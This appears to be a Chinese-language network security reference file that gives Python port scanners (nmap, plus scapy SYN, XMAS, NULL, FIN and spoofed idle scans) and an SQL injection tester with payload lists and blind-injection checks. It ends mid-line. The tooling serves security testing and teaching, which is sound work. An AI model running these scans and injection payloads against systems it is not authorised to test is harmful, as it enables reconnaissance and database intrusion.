---
disable-model-invocation: true
name: hs-ai-skills-security-network-security-reference
description: "网络安全参考文档｜# 网络安全参考文档"
metadata:
  tags: "网络安全参考文档,ai-skills,security,network-security,reference,md"
  category: "ai-skills"
---

# 网络安全参考文档

## 网络安全概述

### 网络安全定义
网络安全是保护计算机网络和数据免受未经授权的访问、使用、披露、破坏、修改或销毁的实践。它涉及硬件、软件和人员的安全措施。

### 网络安全层次
1. **物理层安全**: 保护物理设备和基础设施
2. **网络层安全**: 保护网络通信和连接
3. **系统层安全**: 保护操作系统和系统软件
4. **应用层安全**: 保护应用程序和服务
5. **数据层安全**: 保护存储和传输的数据
6. **人员层安全**: 保护组织的人员和流程

### 网络安全威胁类型
- **被动威胁**: 窃听、流量分析
- **主动威胁**: 伪装、重放、修改、拒绝服务
- **内部威胁**: 恶意内部人员、无意的安全违规
- **外部威胁**: 黑客攻击、恶意软件、网络钓鱼

## 网络扫描技术

### 端口扫描

#### Nmap端口扫描
```python
import nmap
import socket
import threading
from concurrent.futures import ThreadPoolExecutor
import time

class PortScanner:
    def __init__(self):
        self.nm = nmap.PortScanner()
        self.open_ports = []
        self.closed_ports = []
        self.filtered_ports = []
    
    def nmap_scan(self, target, port_range='1-1000', scan_type='-sS'):
        """使用Nmap进行端口扫描"""
        try:
            print(f"开始扫描 {target} 的端口 {port_range}...")
            
            # 执行扫描
            self.nm.scan(target, port_range, arguments=scan_type)
            
            # 解析结果
            for host in self.nm.all_hosts():
                print(f"\n主机: {host} ({self.nm[host].hostname()})")
                print(f"状态: {self.nm[host].state()}")
                
                for proto in self.nm[host].all_protocols():
                    print(f"\n协议: {proto}")
                    
                    ports = self.nm[host][proto].keys()
                    for port in sorted(ports):
                        state = self.nm[host][proto][port]['state']
                        service = self.nm[host][proto][port]['name']
                        version = self.nm[host][proto][port]['version']
                        
                        print(f"端口 {port}/{proto}: {state} - {service} {version}")
                        
                        if state == 'open':
                            self.open_ports.append(port)
                        elif state == 'closed':
                            self.closed_ports.append(port)
                        elif state == 'filtered':
                            self.filtered_ports.append(port)
            
            return {
                'open_ports': self.open_ports,
                'closed_ports': self.closed_ports,
                'filtered_ports': self.filtered_ports
            }
            
        except Exception as e:
            print(f"扫描失败: {e}")
            return None
    
    def tcp_connect_scan(self, target, ports, timeout=3):
        """TCP连接扫描"""
        open_ports = []
        
        def scan_port(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(timeout)
                result = sock.connect_ex((target, port))
                sock.close()
                
                if result == 0:
                    open_ports.append(port)
                    print(f"端口 {port} 开放")
                else:
                    print(f"端口 {port} 关闭")
                    
            except Exception as e:
                print(f"扫描端口 {port} 时出错: {e}")
        
        # 使用线程池加速扫描
        with ThreadPoolExecutor(max_workers=50) as executor:
            executor.map(scan_port, ports)
        
        return open_ports
    
    def syn_scan(self, target, ports):
        """SYN扫描（需要root权限）"""
        try:
            # 使用nmap的SYN扫描
            return self.nmap_scan(target, ','.join(map(str, ports)), '-sS')
        except Exception as e:
            print(f"SYN扫描失败: {e}")
            return None
    
    def udp_scan(self, target, ports):
        """UDP扫描"""
        try:
            # UDP扫描通常较慢
            return self.nmap_scan(target, ','.join(map(str, ports)), '-sU')
        except Exception as e:
            print(f"UDP扫描失败: {e}")
            return None
    
    def service_detection(self, target, ports):
        """服务版本检测"""
        try:
            # 使用-sV参数进行版本检测
            self.nm.scan(target, ','.join(map(str, ports)), arguments='-sV')
            
            services = {}
            for host in self.nm.all_hosts():
                for proto in self.nm[host].all_protocols():
                    for port in self.nm[host][proto].keys():
                        if self.nm[host][proto][port]['state'] == 'open':
                            service_info = {
                                'name': self.nm[host][proto][port]['name'],
                                'product': self.nm[host][proto][port]['product'],
                                'version': self.nm[host][proto][port]['version'],
                                'extrainfo': self.nm[host][proto][port]['extrainfo']
                            }
                            services[port] = service_info
            
            return services
            
        except Exception as e:
            print(f"服务检测失败: {e}")
            return None
    
    def os_detection(self, target):
        """操作系统检测"""
        try:
            # 使用-O参数进行OS检测
            self.nm.scan(target, arguments='-O')
            
            for host in self.nm.all_hosts():
                if 'osmatch' in self.nm[host]:
                    for osmatch in self.nm[host]['osmatch']:
                        print(f"操作系统: {osmatch['name']}")
                        print(f"准确性: {osmatch['accuracy']}%")
                        print(f"类型: {osmatch['osclass']}")
            
        except Exception as e:
            print(f"OS检测失败: {e}")

# 使用示例
scanner = PortScanner()

# 扫描本地主机
target = '127.0.0.1'
ports = list(range(1, 1025))

# Nmap扫描
results = scanner.nmap_scan(target, '1-1000', '-sS')

# TCP连接扫描
open_ports = scanner.tcp_connect_scan(target, [22, 80, 443, 8080])

# 服务检测
services = scanner.service_detection(target, [22, 80, 443])
print(f"检测到的服务: {services}")
```

#### 高级扫描技术
```python
import scapy.all as scapy
import time
import threading
from queue import Queue

class AdvancedScanner:
    def __init__(self):
        self.results = {}
        self.timeout = 2
    
    def syn_half_open_scan(self, target_ip, ports):
        """SYN半开放扫描"""
        results = {}
        
        for port in ports:
            # 构造SYN包
            syn_packet = scapy.IP(dst=target_ip) / scapy.TCP(dport=port, flags="S")
            
            # 发送SYN包并接收响应
            response = scapy.sr1(syn_packet, timeout=self.timeout, verbose=0)
            
            if response:
                if response.haslayer(scapy.TCP):
                    tcp_layer = response.getlayer(scapy.TCP)
                    
                    if tcp_layer.flags == 0x12:  # SYN+ACK
                        # 发送RST包重置连接
                        rst_packet = scapy.IP(dst=target_ip) / scapy.TCP(dport=port, flags="R")
                        scapy.send(rst_packet, verbose=0)
                        results[port] = 'open'
                    elif tcp_layer.flags == 0x14:  # RST
                        results[port] = 'closed'
                    else:
                        results[port] = 'filtered'
                else:
                    results[port] = 'filtered'
            else:
                results[port] = 'filtered'
        
        return results
    
    def xmas_scan(self, target_ip, ports):
        """XMAS扫描"""
        results = {}
        
        for port in ports:
            # 构造XMAS包 (FIN, PSH, URG)
            xmas_packet = scapy.IP(dst=target_ip) / scapy.TCP(dport=port, flags="FPU")
            
            response = scapy.sr1(xmas_packet, timeout=self.timeout, verbose=0)
            
            if response:
                if response.haslayer(scapy.TCP):
                    tcp_layer = response.getlayer(scapy.TCP)
                    if tcp_layer.flags == 0x14:  # RST
                        results[port] = 'closed'
                    else:
                        results[port] = 'open'
                else:
                    results[port] = 'filtered'
            else:
                results[port] = 'open|filtered'
        
        return results
    
    def null_scan(self, target_ip, ports):
        """NULL扫描"""
        results = {}
        
        for port in ports:
            # 构造NULL包 (无标志位)
            null_packet = scapy.IP(dst=target_ip) / scapy.TCP(dport=port, flags="")
            
            response = scapy.sr1(null_packet, timeout=self.timeout, verbose=0)
            
            if response:
                if response.haslayer(scapy.TCP):
                    tcp_layer = response.getlayer(scapy.TCP)
                    if tcp_layer.flags == 0x14:  # RST
                        results[port] = 'closed'
                    else:
                        results[port] = 'open'
                else:
                    results[port] = 'filtered'
            else:
                results[port] = 'open|filtered'
        
        return results
    
    def fin_scan(self, target_ip, ports):
        """FIN扫描"""
        results = {}
        
        for port in ports:
            # 构造FIN包
            fin_packet = scapy.IP(dst=target_ip) / scapy.TCP(dport=port, flags="F")
            
            response = scapy.sr1(fin_packet, timeout=self.timeout, verbose=0)
            
            if response:
                if response.haslayer(scapy.TCP):
                    tcp_layer = response.getlayer(scapy.TCP)
                    if tcp_layer.flags == 0x14:  # RST
                        results[port] = 'closed'
                    else:
                        results[port] = 'open'
                else:
                    results[port] = 'filtered'
            else:
                results[port] = 'open|filtered'
        
        return results
    
    def idle_scan(self, target_ip, zombie_ip, ports):
        """空闲扫描（需要僵尸主机）"""
        results = {}
        
        # 获取僵尸主机的IP ID
        ip_id_probe = scapy.IP(dst=zombie_ip) / scapy.TCP(dport=80, flags="S")
        response1 = scapy.sr1(ip_id_probe, timeout=self.timeout, verbose=0)
        
        if response1:
            initial_ip_id = response1.getlayer(scapy.IP).id
            
            for port in ports:
                # 伪造源IP为僵尸主机向目标发送SYN包
                spoofed_syn = scapy.IP(src=zombie_ip, dst=target_ip) / scapy.TCP(dport=port, flags="S")
                scapy.send(spoofed_syn, verbose=0)
                
                # 再次探测僵尸主机的IP ID
                response2 = scapy.sr1(ip_id_probe, timeout=self.timeout, verbose=0)
                
                if response2:
                    new_ip_id = response2.getlayer(scapy.IP).id
                    
                    # 如果IP ID增加了1，说明目标端口开放
                    if new_ip_id == initial_ip_id + 2:
                        results[port] = 'open'
                    else:
                        results[port] = 'closed'
                    
                    initial_ip_id = new_ip_id
                else:
                    results[port] = 'filtered'
        
        return results

# 使用示例
advanced_scanner = AdvancedScanner()

# 注意：这些扫描需要root权限
# target = '192.168.1.1'
# ports = [22, 80, 443, 8080]

# SYN半开放扫描
# syn_results = advanced_scanner.syn_half_open_scan(target, ports)

# XMAS扫描
# xmas_results = advanced_scanner.xmas_scan(target, ports)

# NULL扫描
# null_results = advanced_scanner.null_scan(target, ports)
```

## Web安全测试

### SQL注入检测

#### SQL注入测试工具
```python
import requests
import time
import re
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

class SQLInjectionTester:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerable_params = []
        self.error_patterns = [
            r"you have an error in your sql syntax",
            r"warning: mysql",
            r"unclosed quotation mark",
            r"microsoft ole db provider",
            r"oracle error",
            r"postgresql error",
            r"sql syntax error",
            r"sqlite_exception",
            r"sqlstate[0-9]{5}",
            r"mysql_fetch_array\(\)",
            r"mysql_num_rows\(\)"
        ]
    
    def test_get_sql_injection(self, params=None):
        """测试GET参数的SQL注入"""
        if params is None:
            # 自动提取表单参数
            params = self.extract_form_parameters()
        
        sql_payloads = [
            "'", '"', "''", '""', "\\", "\\\\", 
            "' OR '1'='1", "\" OR \"1\"=\"1",
            "' OR '1'='1' --", "\" OR \"1\"=\"1\" --",
            "' OR '1'='1' /*", "\" OR \"1\"=\"1\" /*",
            "admin'--", "admin\"--",
            "1' OR '1'='1", "1\" OR \"1\"=\"1",
            "true", "false", "1=1", "1=2"
        ]
        
        for param in params:
            for payload in sql_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                
                try:
                    response = self.session.get(test_url, timeout=10)
                    
                    # 检查SQL错误
                    if self.check_sql_errors(response.text):
                        self.vulnerable_params.append({
                            'parameter': param,
                            'payload': payload,
                            'url': test_url,
                            'method': 'GET',
                            'evidence': self.get_error_evidence(response.text)
                        })
                        print(f"[!] 发现SQL注入漏洞: {param} = {payload}")
                        break
                        
                except Exception as e:
                    print(f"测试参数 {param} 时出错: {e}")
        
        return self.vulnerable_params
    
    def test_post_sql_injection(self, form_data, action_url=None):
        """测试POST参数的SQL注入"""
        if action_url is None:
            action_url = self.target_url
        
        sql_payloads = [
            "'", '"', "''", '""', "\\", "\\\\", 
            "' OR '1'='1", "\" OR \"1\"=\"1",
            "' OR '1'='1' --", "\" OR \"1\"=\"1\" --",
            "admin'--", "admin\"--"
        ]
        
        for param in form_data.keys():
            original_value = form_data[param]
            
            for payload in sql_payloads:
                test_data = form_data.copy()
                test_data[param] = payload
                
                try:
                    response = self.session.post(action_url, data=test_data, timeout=10)
                    
                    # 检查SQL错误
                    if self.check_sql_errors(response.text):
                        self.vulnerable_params.append({
                            'parameter': param,
                            'payload': payload,
                            'url': action_url,
                            'method': 'POST',
                            'evidence': self.get_error_evidence(response.text)
                        })
                        print(f"[!] 发现SQL注入漏洞: {param} = {payload}")
                        break
                        
                except Exception as e:
                    print(f"测试参数 {param} 时出错: {e}")
            
            # 恢复原始值
            form_data[param] = original_value
        
        return self.vulnerable_params
    
    def check_sql_errors(self, response_text):
        """检查SQL错误模式"""
        for pattern in self.error_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        return False
    
    def get_error_evidence(self, response_text):
        """获取错误证据"""
        for pattern in self.error_patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match:
                return match.group(0)
        return ""
    
    def extract_form_parameters(self):
        """提取表单参数"""
        try:
            response = self.session.get(self.target_url)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            forms = soup.find_all('form')
            params = []
            
            for form in forms:
                inputs = form.find_all('input')
                for input_tag in inputs:
                    if input_tag.get('name'):
                        params.append(input_tag.get('name'))
            
            return list(set(params))  # 去重
            
        except Exception as e:
            print(f"提取表单参数失败: {e}")
            return []
    
    def test_time_based_blind_sql(self, params=None):
        """测试基于时间的盲注"""
        if params is None:
            params = self.extract_form_parameters()
        
        time_payloads = [
            "' AND SLEEP(5) --",
            "\" AND SLEEP(5) --",
            "1' AND SLEEP(5) --",
            "1\" AND SLEEP(5) --",
            "'; WAITFOR DELAY '00:00:05' --",
            "\"; WAITFOR DELAY '00:00:05' --"
        ]
        
        for param in params:
            for payload in time_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                
                try:
                    start_time = time.time()
                    response = self.session.get(test_url, timeout=15)
                    end_time = time.time()
                    
                    response_time = end_time - start_time
                    
                    if response_time > 4:  # 响应时间超过4秒
                        self.vulnerable_params.append({
                            'parameter': param,
                            'payload': payload,
                            'url': test_url,
                            'method': 'GET',
                            'type': 'Time-based Blind SQLi',
                            'response_time': response_time
                        })
                        print(f"[!] 发现时间盲注漏洞: {param} = {payload} (响应时间: {response_time:.2f}s)")
                        break
                        
                except Exception as e:
                    print(f"测试参数 {param} 时出错: {e}")
        
        return self.vulnerable_params
    
    def test_boolean_based_blind_sql(self, params=None):
        """测试基于布尔的盲注"""
        if params is None:
            params = self.extract_form_parameters()
        
        true_payloads = [
            "' AND '1'='1",
            "\" AND \"1\"=\"1",
            "1' AND '1'='1",
            "1\" AND \"1\"=\"1"
        ]
        
        false_payloads = [
            "' AND '1'='2",
            "\" AND \"1\"=\"2",
            "1' AND '1'='2",
            "1\" AND \"1\"=\"2"
        ]
        
        for param in params:
            true_responses = []
            false_responses = []
            
            # 测试真条件
            for payload in true_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                try:
                    response = self.session.get(test_url, timeout=10)
                    true_responses.append(len(response.text))
                except:
                    true_responses.append(0)
            
            # 测试假条件
            for payload in false_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                try:
                    response = self.session.get(test_url, timeout=10)
                    false_responses.append(len(response.text))
                except:
                    false_responses.append(0)
            
            # 比较响应长度差异
            avg_true = sum(true_responses) / len(true_responses) if true_responses else 0
            avg_false = sum(false_responses) / len(false_responses) if false_responses else 0
            
            if abs(avg_true - avg_false) > 100:  # 响应长度差异显著
                self.vulnerable_params.append({
                    'parameter': param,
                    'url': self.target_url,
                    'method': 'GET',
                    'type': 'Boolean-based Blind SQLi',
                    'avg_true_response': avg_true,
                    'avg_false_response': avg_fal
